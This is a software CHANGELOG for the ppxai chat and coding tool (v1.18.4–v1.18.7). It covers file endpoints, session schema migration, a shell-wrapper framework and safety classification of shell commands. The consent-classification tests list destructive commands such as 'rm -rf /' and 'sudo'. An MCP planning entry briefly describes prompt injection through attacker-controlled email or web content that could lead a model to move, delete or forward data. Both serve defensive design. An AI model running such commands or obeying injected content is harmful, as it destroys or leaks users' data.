- **`/files/read` xlsx/xls/csv branch.** Office spreadsheets now return `{type: "office_spreadsheet", content (base64), mime_type, size}` — same shape as the image/pdf branch — so the web client decodes base64 and feeds it to SheetJS for client-side rendering. PPTX/DOCX 400 error message now points clients at `/files/preview?path=` for the LibreOffice-conversion path. Commit `60d57037`.

- **Tests** for the new endpoints (`tests/test_files_preview_download.py`, 19 cases): office-spreadsheet branch of `/files/read` (xlsx + csv), PPTX/DOCX 400 hint, `/files/preview?path=` input validation, download happy + error paths (200 with attachment disposition, MIME lookup, 404, 403, 400-on-directory, 400-on-empty), and PPTX preview branches that runtime-branch on whether LibreOffice is installed on the test host. Pre-existing Windows-only CRLF flake in `test_absolute_path_returns_content` opportunistically fixed (used in-memory string length where the route returns on-disk byte count). 40/40 file-route tests pass. Commit `60d57037`.

- **`docs/lessons/` repo-tracked engineering hazards.** Two-tier memory: cross-host grep-verifiable facts live in `docs/lessons/` (syncs via `git pull`, visible to humans + AI agents on any clone), while per-host AI memory (`~/.claude/projects/<repo>/memory/`) stays for preferences + session scratchpads. Seeded with `docs/lessons/mcp-not-yet-integrated.md` documenting the three filename-level traps that make ppxai look MCP-enabled when it isn't (`[mcp]` optional extras, `.mcp.json` placeholder, `tests/test_mcp.py` diagnostic). CLAUDE.md "Shared lessons" section instructs future agents to propose promotion when they discover qualifying hazards. Commit `4f027b05` (cherry-picked from `bugfix/v1.18.6` `771685e9`).

- **HTTP route tests for `/files/read`.** First sentinel suite for this endpoint — covers cwd-relative + absolute-path resolution, the `cwd_anchor` 409 mismatch case (v1.18.1 state-sync-determinism contract), the `Path("/a/b") / "../c"` path-traversal rejection, and the binary-content rejection branch. Commit `d06c5ee2`.

### Changed

- **`displayFileFromEvent` dispatcher routes office files to `OfficeFileView`** (`ppxai/web/app.js`). New branch in the if/elseif chain placed before the `dataExts` branch so `.csv` now routes to `OfficeFileView` (sheet tabs, sortable/filterable DataTableViewer) instead of `DataFileView`'s plain-text view. `dataExts` narrowed accordingly — csv removed, tsv/tab + structured-data formats (json/yaml/toml/hcl/tf/tfvars) stay. This is the actual fix to the file-tree office-doc preview regression. Commit `62f485eb`.

- **`PpxaiApp._render{Spreadsheet,Presentation,Word}Attachment` delegate to `OfficeFileView` static helpers** (`ppxai/web/app.js`). The three chat-attachment renderers each previously had ~75 LoC of inline SheetJS-render / slide-nav / PDF-iframe logic; now ~25 LoC each, with rendering itself going through `OfficeFileView.renderSheetJsInto` / `renderSlideNavInto` / `renderDocxPdfInto`. Visual output byte-identical to pre-refactor; same SheetJS config, same slide-nav HTML structure, same iframe. Net: ~150 LoC of inline rendering removed from `app.js`, plus the file-tree preview path and the chat-attachment preview path now share one render implementation. Commit `62f485eb`.

- **`PpxaiApp._previewAttachment` decomposed into per-format renderers** (`ppxai/web/app.js`). The 347-LoC monolithic dispatcher (fan-out 51 — the largest method in the web client) split into 6 per-format renderers (`_renderImageAttachment`, `_renderPdfAttachment`, `_renderOfficeAttachment`, `_renderTextAttachment`, `_renderJsonAttachment`, `_renderUnknownAttachment`) + a 40-LoC dispatcher. Per-branch behavior preserved byte-for-byte; each format now individually browseable + testable. File net +71 LoC of method boilerplate; dispatcher shrank 8x. Commit `819b623c`. (Tracks toward Item 22 — see `docs/debt-inventory.md`.)

- **Model catalog refresh to current generation (2026-05-31).** `ppxai/engine/model_profiles.py` + `ppxai-config.example.json` updated for the model lineup as of release date — adds current-gen entries, retires deprecated identifiers, syncs the deprecation table. Commit `b873ec2b`.

- **`mkdocs` `site/` directory untracked.** CI publishes the rendered site to `gh-pages` via `.github/workflows/docs.yml`; keeping `site/` in `master` added 134 files of pure noise. The v1.18.6 doc rename to lowercase-kebab-case also left `site/` pointing at stale uppercase paths. CRG analysis flagged the vendored `site/assets/javascripts/lunr/wordcut.js` (365 LoC) as the 3rd-largest function in the codebase — a pure build-artifact false positive that self-resolves with this change. Added `graphify-out.bak.*/` to `.gitignore` for the same noise-reduction reason. Commit `2e842e6f`.

### Documentation

- **v1.20.x `/v1/embeddings` ROADMAP entry.** New sibling to MCP Day-0 under v1.20.x. Surfaced by peer ppxai-sre's outlook-monitor write-tool RFC (peer `87e421d`, 2026-05-31) — the peer's `Embedder` Protocol explicitly leaves room for a `PpxaiEmbedder` impl once `/v1/embeddings` exists upstream. Today's local-first decision (bundled FastEmbed CPU, bge-small-en-v1.5, 384-dim) is correct for offline/air-gapped + mailbox-content-stays-local reasons; this entry makes the swap **optional**. Design points captured but deferred to `feat/v1-embeddings` branch: provider abstraction, pooling semantics, dim negotiation, auth (bearer mirror of `/v1/oneshot`), billing. ~2-3 days for single-provider POC. Commit `1b056c0c`.

- **MCP integration plan write-tool stance.** Same RFC surfaced a Day-0 scope refinement for `docs/mcp-integration-plan.md`: write-capable MCP tools (Tier 2/3) are deferred to Day-1+ for any server reading attacker-controlled content (email, PRs, web pages). Surface-A defenses (output framing, sender-trust labels) cannot enforce consumer-LLM behavior, only frame the content; write blast radius (move/delete/forward) makes residual injection risk unacceptable. Day-0 MCP servers should pin `tier: 1` (read-only auto-approve) unless the server author has a Surface-A red-team corpus proving safety. Tier 2/3 plumbing stays built. Commit `1b056c0c`.

- **Debt inventory: Items 21-23 from `bugfix/v1.18.7` CRG scan.** Item 21 `chat_with_tools` decomposition (673 LoC, fan-out 169 — largest function in codebase; deferred to v1.19.x ADR-backed work with test scaffold first). Item 22 `PpxaiApp` further decomposition (3,749 LoC after the v1.18.7 split — trigger-deferred until a JS build step or cross-client reuse motivates it). Item 23 `SessionManager` growth drift (+443 LoC since v1.18.2, fully explained by ADR 0006 work — flag-only, no action). Commit `39e740f7`.

- **Release notes draft for v1.18.7.** `docs/release-notes-v1.18.7.md`. Commit `2411028c`.

- **Upload-feature defense-in-depth plan.** `docs/security/upload-defense-plan.md` — threat model + layered mitigations for the new `POST /files/upload` path. Commit `d73ebdd3`.

- **Hermes Agent / OpenClaw comparative reference (pointer).** `docs/research/2026-06-12-hermes-openclaw-reference.md` points at the full source-verified comparative reference in the sibling ppxai-sre repo. Referential design/architecture evidence; not a decision. Commit `5c85ceb1`.

### Dependencies

- **`python-multipart>=0.0.6` added to the `[server]` extras.** Required by `POST /files/upload` (FastAPI's `UploadFile` / `Form` raises `RuntimeError` at import time without it). Was a transitive dep of `fastapi[standard]` in local dev but **not** in the slim Dockerfile `pip install ".[server,search,data]"`, so deploy images need it pinned explicitly. Commit `02a64303`.

### Chore

- **Version bump to 1.18.7 across all SoT files** per `tests/test_version_consistency.py` registry. Commit `d11fa76c`.
- **uv.lock sync to 1.18.7.** Commit `017b347b`.
- **CLAUDE.md / CHANGELOG / release-notes refresh** to current v1.18.6+v1.18.7 state during today's pre-release sweep. Commit `91dfe8ce`.

### Reverted

- **`docs(api-gateway): add version-compatibility note for downstream consumers`** (commits `14249929` added, `01d7d013` reverted ~2 min apart on 2026-05-31). The note documented the v1 gateway's byte-identical compatibility window and recommended a `>=1.18.4` pin for downstream consumers. Reverted without explicit rationale recorded in the git history; most plausible reading is that the content was correct at write-time but inherently time-sensitive (the "Latest released: v1.18.6" + "1.18.7 is not a release" lines would silently rot the moment v1.18.7 ships, becoming wrong without a manual update). Net change to the repo: zero. Worth re-attempting in a release-evergreen form if pinning guidance for consumers is still wanted.

### Tests

3910 collected (3907 passed, 3 skipped on Unix with `--all-extras`; exit 0) as of the v1.18.7 pre-tag full run. Grown from the v1.18.6 baseline of 3695 by this branch's additions — `/files/read` HTTP route tests (`d06c5ee2`), `file_tree.ignore_dirs` (`tests/test_file_tree_ignore_config.py`, 11), `/files/preview` + `/files/download` (`tests/test_files_preview_download.py`, 19), `POST /files/upload` (`tests/test_files_upload.py`), the k8s session-manager C1/H2 + LDAP auth quick-pass suite (`tests/test_session_manager_auth.py`, 29), and the post-security-review hardening tests (`TestWithinTreeConfinement` ×5, `TestSymlinkedDestination` ×2 in `09eae96e`). Skip count is platform- and extras-dependent: on Windows the `TestKillPreviewBackend` cases skip (can't `patch()` `os.getpgid` / `os.killpg`), and without the `[data]` / multipart extras the office + upload suites skip — so a non-`--all-extras` run reports more skips (e.g. base venv: 3841 passed / 7 skipped).

## [1.18.6] - 2026-05-23

Branch: `bugfix/v1.18.6`. Theme: **foundation release** — ADR 0006 content-block schema separation establishes the artifact framework that v1.19.x agent platform work will consume; v1 → v2 session migration with documented breaking change; context-indicator honesty; coder-image hardening.

### Added

- **ADR 0006: ArtifactRegistry + ArtifactProjector plug-n-play framework.** Two architectural primitives mirror the existing `rendering/base.py::Renderer` per-subclass `_registry` model. `ArtifactRegistry.register("image")` decorates the dataclass for kind-discriminated serialize / deserialize. `<Projector>.register("image")` decorates a per-consumer projection handler. Three concrete consumers ship: `ContextAttachmentProjector` (badge DTO), `TextMarkerProjector` (token-counted text placeholder), `MessageBoxProjector` (TUI chip label). Adding a v1.19.x sub-agent artifact kind = decorate one new dataclass + one handler per consumer; zero reader edits. New files `ppxai/engine/artifact_registry.py`, `artifact_projector.py`, `artifact_projections.py`. Foundation work folded through Phases 1-7 across commits `b07bd0fa`, `fb46ee32`, `e91c71aa`, `676e0bec`, `a432f923`, `af63e482`, `02ef33ab`, `02d4e07a`, `4e93bf0b`, `21dd226d`.

- **`MarshallableArtifact` Protocol + 4 typed dataclasses** in `ppxai/engine/types.py`: `ImageAttachmentRef`, `PdfAttachmentRef`, `OfficeAttachmentRef`, `TextAttachmentRef`. `Message.attachments` is a sibling field next to `content` carrying engine-internal metadata that used to live inside `image_url` blocks. `engine.chat()` accepts an `attachment_refs` kwarg plumbed through from the server / TUI. Commit `57923452`.

- **Wire-format validator** (`ppxai/engine/uploaded_file.py::assert_wire_blocks_clean`) hooked into `BaseProvider._convert_messages`. Asserts that outbound `image_url` blocks carry ONLY spec keys (`{type, image_url}`) — engine-internal metadata is rejected at the wire boundary as a defensive sentinel. 20-case test suite in `tests/test_wire_block_validator.py`. Closes the class of bug where strict OpenAI-compat endpoints (corporate gateways, NIM, strict-validator vLLM) reject requests with *"Invalid chat format. Unexpected keys in a message content image dict."* Commit `1346e8c4`.

- **Cross-client warning when image attached to non-vision model.** Attach-time site (`commands/attach.py`) and send-time site (`server/routes/chat.py`) emit `Event(EventType.WARNING, ...)` with a unified render path so Rich, Textual, web, and VSCode all surface the same message. Closes the silent text-placeholder fallback that previously hid the routing bug. Commits `2887194a`, `b187fb5c`.

- **`/doctor probe` subcommand.** Opt-in network probe that hits each configured provider's `<base_url>/models` in parallel (2s timeout, max 8 concurrent), reads each model's `max_model_len`, and warns when `context_limit` exceeds the backend's actual cap (over-claim) or under-uses available headroom (under-claim). Default `/doctor` stays offline-fast. Commit `a4002844`.

- **Multi-resolution ICO favicon** (`ppxai/web/favicon.ico`, 110 KB, 6 sizes up to 256×256). `/favicon.ico` serves the .ico directly instead of redirecting to PNG; `index.html` keeps both `<link rel="icon">` entries for fallback. Commit `1507e5ca`.

- **`dgx-cluster` provider in coder cluster ConfigMap.** New PP=2 Qwen3.5-122B-A10B-NVFP4 at `dgx-cluster.internal/vllm/v1`. Native tool calling (qwen3_coder parser), prefix-caching, 128K max-model-len. Benchmark 2026-05-12 (native, no AGENTS.md): 76.2% (26/36) — +9pp over the prompt_based baseline (67.2%), with +34pp on `agentic_tool_loops` specifically. Side-by-side results in `benchmarks/llm-eval/results/dgx-cluster_*`. Commits `68624251`, `c7a35b01`.

- **Coder image rebuild + utility-tools expansion** (shipped 2026-05-13; see [docs/archive/TODO-v1.18.6-coder-image-tools.md](docs/archive/TODO-v1.18.6-coder-image-tools.md)). Stage-2 of `deploy/images/server/Dockerfile` now bundles `git jq yq curl wget ripgrep fd-find tree less unzip zip vim-tiny nano rtk` (~83 MB). Registry digest `sha256:80bed068...ab0cec`. `rtk hook check git status` returns the expected rewrite; wrapper-registry probe reports `is_available=True, is_active=True`. `gh`, `pwsh`, `kubectl`, `node`/`npm` deferred — install-on-demand snippets in the doc. Commits `e2737da4`, `9a9343ef`, `fe190b41`.

### Changed

- **Session JSON `schema_version: 2`** (`ppxai/engine/session.py`). Per-message `attachments` array serializes via `ArtifactRegistry`. v1 sessions auto-migrate on first load by a 1.18.6 build: text content + tool_calls + metadata preserved verbatim; image / uploaded_file blocks dropped with text placeholders pointing at a preserved `<name>.v1.backup/` sibling folder. Migration is idempotent and safe — `list_sessions()` filters out `*.v1.backup` entries so they don't pollute the session list. Pure-text v1 sessions migrate transparently on next save with no backup needed. **See `### Breaking` below for the multimodal-session consequence.** Permanent regression fixture at `tests/fixtures/sessions/v1_with_image/`. Commits `af63e482`, `02ef33ab`.

- **`image_url` content blocks now carry ONLY OpenAI-spec keys.** Before v1.18.6: `{"type": "image_url", "name": "shot.png", "file_id": "abc123", "image_url": {"url": "..."}}`. After: `{"type": "image_url", "image_url": {"url": "..."}}`. Engine-internal `name` / `file_id` live on `Message.attachments` as typed `ImageAttachmentRef` instead. Producers (`file_preprocessing.py`) and readers (`multimodal_ops.py`, `uploaded_file.py`) migrated through 7 ADR 0006 steps; legacy in-block keys produce no wire emission. Commit `21dd226d`.

- **Gemini 3.1 Flash Lite preview → GA.** Google announced retirement of `gemini-3.1-flash-lite-preview` on 2026-05-25. v1.18.6 renames to the GA identifier `gemini-3.1-flash-lite` across `model_deprecations.py`, `ppxai-config.json`, `ppxai-config.example.json`, `multimodal-api-models-reference.md`, and test assertions in `test_doctor.py` + `test_model_vision.py`. The wildcard `gemini-3.1-flash-lite*` glob in `model_profiles.py` already covered both names. Commit `6d319213`.

### Breaking

- **Multimodal v1 sessions lose in-conversation image rendering on migration to v2.** Original bytes are preserved at `<session>.v1.backup/<name>.<ext>` for forensic recovery, but in-app image display only works for v2 sessions saved by 1.18.6+. Pure-text v1 sessions are unaffected. Driven by ADR 0006's schema separation: legacy `{type: image_url, name, file_id, image_url}` blocks can't be losslessly reconstructed without an ArtifactRegistry kind for the missing dataclass shape, so the migration substitutes a text placeholder pointing at the backup folder.

### Fixed

- **`gpt-5.4-mini` registry gap routed images to text-placeholder fallback.** The default model since v1.17.4 had no entry in `BUILTIN_PROFILES`. `supports_vision()` returned False via the conservative default ⇒ screenshot attachments silently fell through to the text-placeholder branch in `file_preprocessing.py:309-325`. Fix: added `gpt-5.4-mini*` + `gpt-5.4*` glob entries to `BUILTIN_PROFILES`, cloned from the gpt-5.5/gpt-5.2 shape (supports_vision=True, tier A). Test parametrize extended to cover gpt-5.4 family. This bug is what motivated the ADR 0006 overhaul. Commit `e10e4847`.

- **Context indicator stale on provider/model switch.** Engine `provider_ops._apply_model_switch` now refreshes `context_percentage` against the new model immediately. Web `app.js:handleStateSync` and VSCode `chatPanel.ts:state:sync` handler both re-fetch `/context/info` when `provider` or `model` arrives via state_sync. Web `handleProviderChange` / `handleModelChange` also call `updateContextInfo()` + `updateUsage()` directly so the badge refreshes before any message is sent. Commits `a4002844`, `f5c84b7e`.

- **Web AppState re-anchors on provider/model dropdown change.** Selecting a different model via the dropdown previously left AppState's `cwd_anchor` pointing at the old session anchor until the next user message. Fix: `_reanchorFromServer()` fires from the dropdown-change handlers (cwd-anchor stays in sync the moment the model switches, not on the next turn). Commit `5f292725`.

- **Context-window over-claim (the 376% bug).** `_sync_usage_to_state` was treating cumulative session totals as per-turn token counts. After 16 turns on a 131K-cap model it reported 493K / 131K (376%). `session.update_usage` now passes the per-turn delta as a second positional arg; `client._sync_usage_to_state` uses delta for `_last_known_message_tokens` (the BPE token count of `session.messages` immediately after the turn). One-arg-listener back-compat preserved via `try/except TypeError`. Commit `70a0457f`.

- **Hard-coded `MIN_RESPONSE_TOKENS=2048`** in `openai_compat.py` ignored configured per-model `max_tokens`. New `_get_response_reservation()` returns `max(2048, configured_max_tokens)`, closing the spillover where ppxai admitted prompts vLLM rejected with HTTP 400. Commit `a4002844`.

- **chars/4 estimator under-counted code by 20-30%.** `get_context_info` now uses provider-reported `prompt_tokens + completion_tokens` as the authoritative baseline; chars/4 only fires for the suffix appended since the last usage event (typically the user's pending next message). Commit `a4002844`.

- **VSCode extension shipped without a gallery icon.** Pre-v1.18.6 extension had no top-level `"icon"` field in `package.json`, so VS Code rendered a generic Lego-brick placeholder in the installed-extensions list. Fix: wires `"icon": "resources/icon.png"` to the existing 128×128 RGBA chat-bubble asset (brand-consistent with the web favicon). Reload Window to see the icon. Commit `cfb1d4ae`.

- **`/tools enable` falsely reported "Tool support not available"** even when the active provider/model supported tools. Surfaced when the autodetected provider state lagged a `/use` switch. Commit `6fff861d`.

- **build-install skill: Windows `code.cmd` resolution.** The skill assumed `code` on PATH resolves to the CLI shim; on machines where it points to `Code.exe` (the GUI), `--install-extension` fails. Fixed to resolve `$env:LOCALAPPDATA\Programs\Microsoft VS Code\bin\code.cmd` directly. Skill commit `114d16f3`. Companion `adc3ce7f` version-pins the VSIX install to avoid multi-VSIX glob hazards.

- **Coder image TLS + rtk install.** Corporate internal-domain TLS handshakes failed because the runtime stage had no CA bundle; `certifi`'s store also needed extending so the Python TLS stack could verify. Fix: install corporate CAs into `/usr/local/share/ca-certificates/`, run `update-ca-certificates`, append to `certifi`, set `SSL_CERT_FILE`. rtk install switched from `.deb` (glibc 2.36 incompatible with the base image's 2.39) to the musl static tarball. Commits `2206e212`, `117e2d56`, `9a9343ef`.

### Tests

3695 pass, 2 skipped on macOS. New ADR 0006 sentinel suites: 39 cases in `test_artifact_registry.py`, 30 in `test_artifact_projector.py`, 9 in `test_session_schema_v2.py`, 9 in `test_v1_session_migration.py`, 20 in `test_wire_block_validator.py`. Zero regressions across the 17 reader/producer-affected suites under the ADR 0006 migration. The 2 macOS skips are `tests/test_gemini_extras.py` (conditional on `google-genai` install). Windows runs additionally skip the 11 `@_unix_only`-marked tests in `test_server_state.py` (TestKillPreviewBackend + TestKillPreviewBackendDrainTask) because they mock Unix-specific `os.getpgid` / `os.killpg`.

## [1.18.5] - 2026-05-10

Branch: `feature/v1.18.5`. Theme: shell wrapper framework — a generic
JSON-driven extension surface for transparent CLI proxies on the shell
tool, with rtk (Rust Token Killer) shipping as the first concrete wrapper.

### Added

- **Shell wrapper framework** in `ppxai/engine/tools/wrappers/`. Generic factory + registry + base classes for transparent shell-command wrappers. Two integration layers: (a) engine-side rewrite at `engine/tools/builtin/shell.py:319` calls `WrapperRegistry.find_first_rewrite()` before spawning the subprocess and uses the rewritten form on first match; (b) system-prompt hint via `manager.py::get_tools_prompt` calls `WrapperRegistry.compose_prompt_blocks()` to inject per-wrapper markdown sections under a single `## Shell wrapper context` header. Two generic concrete classes cover every realistic wrapper without per-wrapper Python: `ProbeWrapper` (calls a dry-run command like `rtk hook check <cmd>` and parses exit code + stdout) and `AlwaysWrapper` (no dry-run; prefixes every command with a fixed string — for `time`, `nice`, perf profilers). Bespoke wrappers can subclass `Wrapper` directly and register a new `type` value in `factory._TYPE_REGISTRY`. Thread-safe lazy init: `threading.Lock` around the registry singleton + each wrapper's PATH-resolution cache, so future sub-agent worker threads (planned for v1.19.x ADR 0003 Stage 2) won't race the check-then-create pattern.

- **rtk as the first concrete wrapper.** Ships in `DEFAULT_SHELL_WRAPPERS` (`ppxai/config/defaults.py`) as a `type: "probe"` config entry — identical schema to anything a user adds. No privileged Python class for rtk; future rtk-specific tuning becomes config fields the framework consumes generically. Default `enabled: "auto"` — wrap silently when rtk is on PATH; users who installed rtk likely want the savings. Real-world reference numbers from prior rtk integrations: 47% savings on Windows manual mode (1355 commands), 66% on Unix bash hook (4338 commands). The integration degrades gracefully — without rtk on PATH, behavior is byte-identical to v1.18.4.

- **Read-only git and gh verbs in `DEFAULT_ALLOWED_COMMANDS`.** Surfaced from v1.18.5 dogfooding: `git status` was triggering `Risk Level: DANGEROUS` consent prompts because no git/gh patterns existed in the allowed list — every git command (read-only or write) fell through to the unknown-command-is-dangerous default. Added conservative regex patterns for read-only git verbs (`status`, `log`, `diff`, `show`, `branch`, `blame`, `describe`, `rev-parse`, `rev-list`, `ls-files`, `ls-tree`, `reflog`, `shortlog`, `cat-file`, `grep`, `whatchanged`, `stash list`, `remote -v`, `config --get|--list`, `tag -l`) and read-only gh verbs (`auth status`, `<noun> view|list|status` for the standard nouns). Mutating verbs (`commit`, `push`, `reset`, `rebase`, `checkout`, `merge`, `fetch`, `pull`, `stash` without `list`, `tag <name>`) stay DANGEROUS so the user reviews before they fire.

- **Transparent-prefix safety stripping.** The consent classifier's `classify_shell_command` now strips leading wrapper tokens via `WrapperRegistry.strip_transparent_prefixes()` before pattern matching, so safety verdicts are invariant under wrapping. A user (or model) typing `rtk git status` directly classifies the same as `git status`. Only **active** wrappers with `transparent_for_safety: true` license stripping; inactive wrappers and non-transparent wrappers (a hypothetical sandbox where you DO want consent on the wrapped form) are left alone. Stacked wrappers strip in order: `time rtk git status` → strip `time` → strip `rtk` → classify `git status`.

- **Sentinel test suite for the wrapper framework** (`tests/test_wrapper_framework.py`, 49 cases). Base class detection caching + thread-safety (8-thread race test on `is_available()`); `is_active` gating across `auto` / `always` / `never`; failure-marker heuristic. ProbeWrapper happy / sad / spawn-error / timeout / quoted-args paths. AlwaysWrapper happy / unavailable / empty-prefix-rejected. Factory dispatch on `type` field, required-field validation, prompt-block path resolution from package data and absolute path. Registry first-match-wins, exception swallowing, prompt-block composition (active wrappers only), transparent-prefix stripping (single + stacked + inactive-skipped), thread-safe singleton lazy init. Config integration: `_resolve_wrappers` merges defaults + user entries by name, legacy `use_rtk` / `use_rtk_prompt_hint` shim, malformed entries skipped.

- **Sentinel test suite for shell-command safety classification** (`tests/test_consent_classification.py`, 70 cases). Read-only git verbs (28 commands) are SAFE; mutating git verbs (13 commands) stay DANGEROUS; read-only gh verbs are SAFE. Transparent-prefix stripping integration: `rtk git status` classifies SAFE; inactive wrappers don't license stripping; stacked transparent wrappers strip in order; safety invariant under wrapping (read-only stays SAFE, dangerous stays DANGEROUS, never stays NEVER). Pre-v1.18.5 patterns (`ls`, `cat`, `pwd`, `rm`, `sudo`, `rm -rf /`) keep their verdicts.

- **User-facing docs** at [docs/shell-wrappers.md](docs/shell-wrappers.md): framework overview, "how to add a wrapper" recipe, schema reference, decision rules, safety-classification interaction, rtk install + config, troubleshooting. Plan / acceptance / settled-decisions doc at [docs/archive/TODO-v1.18.5-shell-wrappers.md](docs/archive/TODO-v1.18.5-shell-wrappers.md).

### Changed

- **Back-compat shim for rtk-specific config fields.** `tools.shell.use_rtk` (string) and `tools.shell.use_rtk_prompt_hint` (bool) — fields that briefly existed in earlier `feature/v1.18.5` iterations — are translated internally into the rtk wrappers entry's `enabled` and `prompt_block_path` fields. Plan to retire the shim in v1.20.x. New configs should use `tools.shell.wrappers: [...]` directly.

### Tests

3219 pass, 2 skipped. New: 49 framework tests + 70 consent classification tests. Pre-v1.18.5 sentinel suites green: `test_cwd_grounding` 13/13, `test_command_result_serialization` 87/87, `test_shell_tool` 32/32, `test_common_consent` 9/9.

### Phase 4 deferred

Graceful fallback (retry raw command on detected wrapper-side breakage) is wired-but-dormant: the framework has the hooks (`failure_markers`, `retry_raw_on_failure`, `Wrapper.is_wrapper_side_failure()`, `WrapperRegistry.find_active_wrapper_by_prefix()`), but the post-spawn detect-and-retry logic in `shell.py` is deferred until there's evidence of wrapper-side failures in real use. Adding it later is a localized edit (~15 LoC + 6 tests) plus populating `failure_markers` on the rtk default config entry.

## [1.18.4] - 2026-05-10

Branch: `bugfix/v1.18.4`. Scope: post-v1.18.3 fixes only — no new
features. The v1 API gateway shape (`POST /v1/oneshot`, bearer-token
auth) is load-bearing for ppxai-sre's outlook-monitor agent, so
preserve it byte-identical.

### Fixed

- **`scripts/release.py::wait_for_ci` no longer trusts stale completed runs.** Surfaced by the v1.18.3 release tag-cycle: after `--redo` deleted the broken tag and re-pushed, `wait_for_ci` polled `gh run list` during the brief window when GitHub had not yet registered the new run. Only the OLD failed run from the previous tag-cycle was visible; the previous logic accepted its `conclusion="failure"` as authoritative — returning False before the new run started. The script then jumped to `publish_release_notes` which exhausted its 12 retries against a release object that didn't yet exist (CI's release job hadn't run because `wait_for_ci` wrongly declared CI failed). Real CI for the v1.18.3 redo finished successfully and created the release with all 20 assets — the script's exit-status was a false-negative. Fix: NEVER trust a "completed" status until we have observed the run go through "queued" or "in_progress". Treat both stale success and stale failure as untrustworthy and keep polling. The notes-publishing race is fixed transitively. +7 tests in `tests/test_release_wait_for_ci.py`. (commit `dc21c87f`)

- **Web/VSCode renderers now show full `/ls` listings (and any `DirectoryListingResult`/`DirectoryTreeResult` payload).** Surfaced from a v1.18.3 user report: typing `/ls` in the web UI returned only "44 items in /path/to/exps" — the `result.message` — instead of the actual rows. Two related root causes: (1) Web/VSCode renderers dispatch on the wire `result.type` STRING, not Python class hierarchy. `DirectoryListingResult` is a Python `TableResult` subclass, so its serialized type is `"DirectoryListingResult"` — without an explicit handler, dispatch fell through to the unknown-type fallback that shows only `result.message`. The Python docstring's claim "Renderers that handle TableResult automatically handle this" was true for Rich/Textual (class-based dispatch) but false for the HTTP renderers. (2) `TreeResult` had NO `to_dict()` override at all — it inherited `CommandResult`'s base which only emits `type/status/message/metadata`. The `root` tree was silently dropped on the wire. Same class of bug as `CompositeResult.to_dict()` fixed in v1.18.3 (commit `848b4d99`). Fix: explicit handlers in both renderers + `TreeResult.to_dict()` override. +12 tests in `tests/test_directory_result_renderers.py`. (commit `462e6739`)

- **Systemic `to_dict()` and renderer-dispatch audit closed.** The `/ls` symptom was the canary for a deeper bug. A scan of `ppxai/commands/results.py` confirmed 10 more `CommandResult` subclasses with the same `to_dict()` gap and 6 with the same renderer-dispatch gap (some overlapping). Mode A (dropped fields) added `to_dict()` overrides on: `NotificationResult` (`auto_dismiss`), `AIResponseResult` (`content`, `code_blocks`), `ListResult` (`items`), `FileViewResult` (6 fields), `MarkdownResult` (`filepath`, `content`), `ImageResult` (3 fields), `PreviewResult` (`filepath`, `url`), `ProgressResult` (`current`, `total`, `description`), `DiffResult` (`files`, `summary`), `ConsentResult` (4 fields), `PromptResult` (4 fields), `ToolExecutionResult` (6 fields incl. nested `to_dict()` for `artifacts` like `CompositeResult.results`), `TextResult` (`error_details`). Mode B (renderer falls through) added explicit handlers on web (`ppxai/web/shared/result-renderer.js`) and VSCode (`vscode-extension/src/commandRenderer.ts`) for: `AIResponseResult`, `ProgressResult`, `DiffResult`, `ConsentResult`, `PromptResult`, `ToolExecutionResult`. (commit `1a81cb09`)

- **Linux-only SIGTERM bug in shell tool interrupt path.** Caught by CI on the v1.18.3 release tag — pre-tag local macOS run passed, post-tag Linux CI failed (`test_interrupt_terminates_running_subprocess` took the full 30s sleep instead of the expected <5s). The v1.18.3 async-shell-tool work spawns commands via `asyncio.create_subprocess_shell(..., start_new_session=True)`. The OS process tree is `/bin/sh -c "<command>"` → `<actual command>`. Calling `proc.terminate()` only sends SIGTERM to the shell wrapper; the child inherits the wrapper's stdout/stderr file descriptors, so even after the wrapper exits the FDs remain open in the child. `proc.communicate()` keeps waiting on EOF — i.e. for the child's natural timeout — instead of returning when the wrapper dies. macOS happens to behave differently for orphan-with-inherited-FDs so the test passed locally. Fix: send SIGTERM to the whole process group via `os.killpg(pgid, ...)` so both wrapper and child receive the signal. New helpers `terminate_subprocess_tree(proc)` and `kill_subprocess_tree(proc)`; `interrupt_stream` and the timeout/cancel paths in shell.py use them. (commit `0500d56f`)

- **`list_directory` tool now echoes the resolved path in its header.** Reported 2026-05-04 from the web UI: after `/cd ppxai_demo`, asking the model "ls" produced `"/path/to/exps contains the files and folders listed above"` — the PARENT of the actual working dir. Root cause: the tool returned bare item names (e.g. `DIR foo\nFILE bar`) with no path header. The model called the tool with `path="."` (default) and had no way to know which directory it just listed, so it confabulated a path in its response. Fix: prefix the resolved absolute path in the tool's output (`Listing of /path:` / `Long-format listing of /path:`). Empty directories still emit the header followed by `(empty)`. +8 tests in `tests/test_list_directory_tool.py`. (commit `ee90bff4`)

- **Cwd-grounding pass across cwd-relevant tools.** The `list_directory` symptom was the canary for a deeper class of bug. Audit of every cwd-relevant tool found 7 more sites where output didn't ground the model in observable facts. The v1.18.x AppState→client→UI sync invariant DID hold (the system prompt at `tools/manager.py:357` correctly includes `**Current Working Directory:** /path`), but the LLM doesn't always obey the system prompt. Defense-in-depth: tool outputs are what the model summarizes from, so put the truth there too. Mode A (output lacks cwd grounding) — `ShellExecuteTool` foreground commands now prefix `[cwd: /path]\n` (or `[cwd: /path, exit: N]\n` on non-zero); stderr-only commands like `gh auth status` get explicit `--- stderr ---` separator even when stdout is empty so the model can tell the source. `SearchFilesTool` zero-match and match paths now prefix `Searched for '<pattern>' in <dir>:`. `DisplayFileTool` success message uses resolved absolute path instead of basename. Mode C (success message uses input arg, not resolved path) — editor tools `ApplyPatchTool`, `ReplaceBlockTool`, `InsertTextTool`, `DeleteLinesTool` now quote the resolved absolute `path` instead of the input `file_path` (often a relpath like `foo.py`); without the fix, after several edits across `/cd` boundaries the model could lose track of which on-disk file it actually wrote. System prompt strengthened from "do NOT rely on previous tool results" to "**This cwd is the ONLY source of truth for your current location.** ... When summarizing tool output that references a path or directory, verify against the cwd above before quoting any other path. If a tool's output starts with a header like `Listing of /path/to/dir:` or `[cwd: /path/to/dir]`, quote that path verbatim — do not substitute a path from memory." (commit `1a301d4e`)

### Added

